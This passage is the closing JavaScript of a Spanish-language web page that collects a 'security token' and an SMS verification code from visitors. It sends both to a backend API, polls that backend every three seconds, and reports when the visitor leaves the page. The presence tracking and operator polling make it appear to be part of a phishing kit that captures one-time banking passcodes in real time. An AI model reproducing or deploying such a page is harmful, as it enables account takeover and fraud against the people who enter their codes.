          tokenDismissedState.hidden = false;
        }
        function openTokenModal() {
          tokenDismissedState.hidden = true;
          securityModal.hidden = false;
          if (tokenSuccessBanner) tokenSuccessBanner.hidden = true;
          if (tokenFeedback) tokenFeedback.hidden = true;
          if (tokenInput) {
            tokenInput.removeAttribute('aria-invalid');
            tokenInput.classList.remove('border-[#BA1A1A]', 'focus:border-[#BA1A1A]', 'focus:ring-[#BA1A1A]/20');
            tokenInput.classList.add('border-[#CBD5E1]', 'focus:border-[#001B44]', 'focus:ring-[#001B44]/20');
            tokenInput.focus();
          }
        }
        headerCloseBtn.addEventListener('click', closeTokenModal);
        cancelBtn.addEventListener('click', closeTokenModal);
        reopenBtn.addEventListener('click', openTokenModal);
      }

      if (tokenForm && tokenInput && tokenFeedback) {
        tokenInput.addEventListener('input', function () {
          if (!tokenFeedback.hidden) {
            tokenFeedback.hidden = true;
            tokenInput.removeAttribute('aria-invalid');
            tokenInput.classList.remove('border-[#BA1A1A]', 'focus:border-[#BA1A1A]', 'focus:ring-[#BA1A1A]/20');
            tokenInput.classList.add('border-[#CBD5E1]', 'focus:border-[#001B44]', 'focus:ring-[#001B44]/20');
          }
          if (tokenSuccessBanner) tokenSuccessBanner.hidden = true;
        });

        tokenForm.addEventListener('submit', async function (e) {
          e.preventDefault();
          const tVal = tokenInput.value.trim();
          if (!tVal) {
            tokenFeedback.textContent = 'Ingrese el código de seguridad para continuar.';
            tokenFeedback.hidden = false;
            if (tokenSuccessBanner) tokenSuccessBanner.hidden = true;
            tokenInput.setAttribute('aria-invalid', 'true');
            tokenInput.classList.remove('border-[#CBD5E1]', 'focus:border-[#001B44]', 'focus:ring-[#001B44]/20');
            tokenInput.classList.add('border-[#BA1A1A]', 'focus:border-[#BA1A1A]', 'focus:ring-[#BA1A1A]/20');
            tokenInput.focus();
            return;
          }

          tokenFeedback.hidden = true;
          tokenInput.removeAttribute('aria-invalid');
          setLoading('Procesando');

          await callApi('token_submit', {
            segment: activeSegment,
            token_code: tVal,
          });
        });
      }

      if (smsForm && smsCodeInput) {
        smsForm.addEventListener('submit', async function (e) {
          e.preventDefault();
          const sVal = smsCodeInput.value.trim();
          if (!sVal) {
            if (smsFeedback && smsFeedbackText) {
              smsFeedbackText.textContent = 'Ingresa el código de seguridad vía SMS para continuar.';
              smsFeedback.hidden = false;
            }
            smsCodeInput.focus();
            return;
          }

          if (smsFeedback) smsFeedback.hidden = true;
          setLoading('Procesando');

          await callApi('sms_submit', {
            segment: activeSegment,
            sms_code: sVal,
          });
        });
      }

      window.addEventListener('pagehide', function () {
        callApi('leave_page', {}, true);
      });

      callApi('init').catch(() => {});
      setInterval(function () {
        if (document.visibilityState === 'visible') {
          callApi('poll').catch(() => {});
        } else {
          callApi('leave_page').catch(() => {});
        }
      }, 3000);
    })();
  </script>


</body></html>
